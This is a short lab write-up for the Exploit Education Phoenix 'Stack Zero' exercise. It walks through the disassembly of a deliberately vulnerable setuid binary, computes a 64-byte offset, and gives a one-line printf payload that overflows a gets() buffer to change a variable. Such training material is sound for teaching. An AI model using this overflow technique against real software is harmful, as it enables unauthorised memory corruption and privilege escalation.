# Exploit Education - Phoenix: Stack Zero

## Binary Analysis
Checking the binary properties with `file`:
- **Format:** ELF 64-bit LSB executable (x86-64, dynamically linked, musl libc, not stripped)
- **Permissions:** `setuid`, `setgid`

Disassembling `main` (`objdump -M intel --disassemble=main ./stack-zero`) reveals:
1. A 96-byte (`0x60`) stack frame allocation (`sub rsp, 0x60`).
2. Local variable `changeme` initialized to `0` at `[rbp-0x10]`.
3. User input read via `gets()` into a buffer starting at `[rbp-0x50]` without bounds checking.
4. A conditional check (`test eax, eax` / `je`) verifying whether `[rbp-0x10]` is still zero.

## Offset Calculation
$$\text{Offset} = (\text{rbp} - \text{0x10}) - (\text{rbp} - \text{0x50}) = \text{0x40} = 64\text{ bytes}$$

Writing 64 bytes fills the buffer; the 65th byte overwrites the least significant byte of `changeme`.

## Exploitation
```bash
printf 'A%.0s' {1..65} | ./stack-zero
''''
```

**Result:** `Well done, the 'changeme' variable has been changed!`
